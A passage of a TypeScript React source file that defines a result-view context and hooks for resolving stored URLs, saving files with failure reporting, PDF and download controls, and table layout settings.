    const ownDownloads =
      result !== undefined || files !== undefined || pdf !== undefined || askFileName !== undefined;
    if (!ownDownloads && tableLayout === undefined && framed === undefined) return env;
    return {
      ...env,
      ...(tableLayout === undefined ? {} : { tableLayout }),
      ...(framed === undefined ? {} : { framed }),
      ...(ownDownloads
        ? {
            downloads: {
              result: result ?? env.downloads?.result,
              files: files ?? env.downloads?.files,
              pdf: pdf ?? env.downloads?.pdf,
              askFileName: askFileName ?? env.downloads?.askFileName,
            },
          }
        : {}),
    };
  }, [env, result, files, pdf, askFileName, tableLayout, framed]);
  return <ResultEnvContext value={merged}>{children}</ResultEnvContext>;
}

/**
 * The resolver, already applied.
 *
 * Every file arm calls this rather than reading the context and remembering to
 * apply it: `useResolvedUrl(url)` is the URL to actually use, and a component
 * that forgets to call it is the bug this shape prevents. An unresolvable
 * reference comes back as the reference, so the arms' own `viewableUrl` check
 * still decides whether it can be linked or only named — and, when it can, what
 * string they use.
 */
export function useResolvedUrl(url: string): string {
  return use(ResultEnvContext).resolveUrl?.(url) ?? url;
}

/** For the non-React readers that need the same answer (previewability). */
export function useResolveUrl(): ResolveUrl | undefined {
  return use(ResultEnvContext).resolveUrl;
}

/** The host's stored-text loader, when it supplies one. */
export function useLoadText(): LoadText | undefined {
  return use(ResultEnvContext).loadText;
}

/**
 * The two resolvers an HTML page's stored pictures are answered by, stable
 * while the host's functions are, for the page's preview, PDF and download.
 */
export function useMarkupResolvers(): MarkupResolvers {
  const { resolveUrl, resolveUrls } = use(ResultEnvContext);
  return useMemo(() => ({ resolveUrl, resolveUrls }), [resolveUrl, resolveUrls]);
}

/** The host's smaller copies of a picture, when it supplies them. */
export function useResolveRendition(): ResolveRendition | undefined {
  return use(ResultEnvContext).resolveRendition;
}

/** The host's way to a PDF of a document the browser cannot render, when it supplies one. */
export function useResolveDocumentPdf(): ResolveDocumentPdf | undefined {
  return use(ResultEnvContext).resolveDocumentPdf;
}

/** The host's way to another source of a recording the browser refused, when it supplies one. */
export function useResolveAudioCopy(): ResolveAudioCopy | undefined {
  return use(ResultEnvContext).resolveAudioCopy;
}

/** The host's way to a stored document's bytes, when it supplies one. */
export function useLoadBytes(): LoadBytes | undefined {
  return use(ResultEnvContext).loadBytes;
}

/** The pdf.js worker the host supplies, when it supplies one. */
export function usePdfWorker(): PdfWorkerConfig | undefined {
  return use(ResultEnvContext).pdfWorker;
}

/** The host's way to open a link to another page, when it supplies one. */
export function useOpenExternal(): OpenExternal | undefined {
  return use(ResultEnvContext).openExternal;
}

/** The share-URL minter, when the host supplies one. */
export function useResolveShareUrl(): ResolveShareUrl | undefined {
  return use(ResultEnvContext).resolveShareUrl;
}

/**
 * How saved files reach the reader: the host's function, or the browser tab's,
 * wrapped so that every control asking can rely on the answer.
 *
 * - A root-relative URL is made absolute against this document before it is
 *   handed over, so a host delivering outside the view's frame reads
 *   `/api/assets/x` as the view did rather than against its own page.
 * - A delivery that throws, before returning a promise or by rejecting one,
 *   has delivered nothing it can vouch for, so every file is reported failed. A
 *   host function that is not `async` and throws on a missing bridge would
 *   otherwise leave the control that asked waiting for good, and say nothing.
 *   So has one that resolves to something with no `failed` list.
 * - An HTML page saved as its text has the stored references its pictures name
 *   resolved first, through the same resolvers its preview used, so the saved
 *   file shows its pictures when opened.
 */
export function useSaveFiles(): SaveFiles {
  const save = use(ResultEnvContext).saveFiles ?? saveInBrowser;
  const resolvers = useMarkupResolvers();
  return useCallback((files) => deliver(save, files, resolvers), [save, resolvers]);
}

async function deliver(
  save: SaveFiles,
  files: readonly SaveFile[],
  resolvers: MarkupResolvers,
): Promise<SaveResult> {
  const handed = await Promise.all(
    files.map(async (file): Promise<SaveFile> => {
      if (file.url !== undefined) return { ...file, url: absoluteUrl(file.url) };
      if (file.mimeType !== 'text/html') return file;
      return { ...file, text: await resolveHtmlStorageUrls(file.text, resolvers) };
    }),
  );
  try {
    // Read as a host may actually answer: one typed loosely, a bridge that
    // resolves `any`, can hand back an object with no `failed` list. It cannot
    // vouch for anything then, and reading the list off it would throw inside
    // the control that asked, which for a file's button is a render error that
    // takes the whole view down.
    const result = (await save(handed)) as Partial<SaveResult> | undefined;
    if (Array.isArray(result?.failed)) return { failed: result.failed };
    return {
      failed: handed.map((file) => ({ file, reason: 'The save function reported no result' })),
    };
  } catch (error) {
    const reason = error instanceof Error ? error.message : String(error);
    return { failed: handed.map((file) => ({ file, reason })) };
  }
}

/** Whether the whole-result download control is drawn. */
export function useResultDownloadShown(): boolean {
  return use(ResultEnvContext).downloads?.result ?? true;
}

/** Whether a file of this kind carries its own download button. */
export function useFileDownloadShown(kind: DownloadFileKind): boolean {
  const files = use(ResultEnvContext).downloads?.files ?? true;
  return typeof files === 'boolean' ? files : files.includes(kind);
}

/** The host's recording behind a transcript, when it supplies the seam. */
export function useTranscriptRecordingFor(): TranscriptRecordingFor | undefined {
  return use(ResultEnvContext).transcriptRecording;
}

/** The host's reading of a missing result's reason, when it has one of its own. */
export function useReadAbsenceReason(): ReadAbsenceReason | undefined {
  return use(ResultEnvContext).readAbsenceReason;
}

/** Whether an HTML page carries its "Download PDF" control. */
export function usePdfSaveShown(): boolean {
  return use(ResultEnvContext).downloads?.pdf ?? true;
}

/** The host's own PDF maker, when it supplies one. */
export function useRenderPdf(): RenderPdf | undefined {
  return use(ResultEnvContext).renderPdf;
}

/** Whether a download asks the reader for the file's name first. */
export function useAskFileName(): boolean {
  return use(ResultEnvContext).downloads?.askFileName ?? false;
}

/** The prose-image policy, defaulted to the safe answer for a host that stated none. */
export function useProseImages(): ProseImages {
  return use(ResultEnvContext).proseImages ?? 'link';
}

/**
 * The column budget a table of records starts from when the host states none.
 *
 * Five columns of short values fit a method app's result panel once the name
 * has its floor: the name, and four values a reader compares down a column. See
 * `docs/result-view.md` for how the columns are chosen.
 */
const DEFAULT_TABLE_COLUMNS = 5;

/**
 * The column budget, normalised: the default when the host stated none (or a
 * `NaN`), a whole number otherwise, and never below one. `Infinity` passes
 * through, and is how a host shows every column.
 */
export function useTableColumns(): number {
  const budget = use(ResultEnvContext).tableColumns;
  if (budget === undefined || Number.isNaN(budget)) return DEFAULT_TABLE_COLUMNS;
  return Math.max(1, Math.floor(budget));
}

/** The table layout, defaulted to the scroller every host had before it was a choice. */
export function useTableLayout(): TableLayout {
  return use(ResultEnvContext).tableLayout ?? 'scroll';
}

/** Whether a host's panel frames the result, so its tables draw no box of their own. */
export function useResultFramed(): boolean {
  return use(ResultEnvContext).framed ?? false;
}
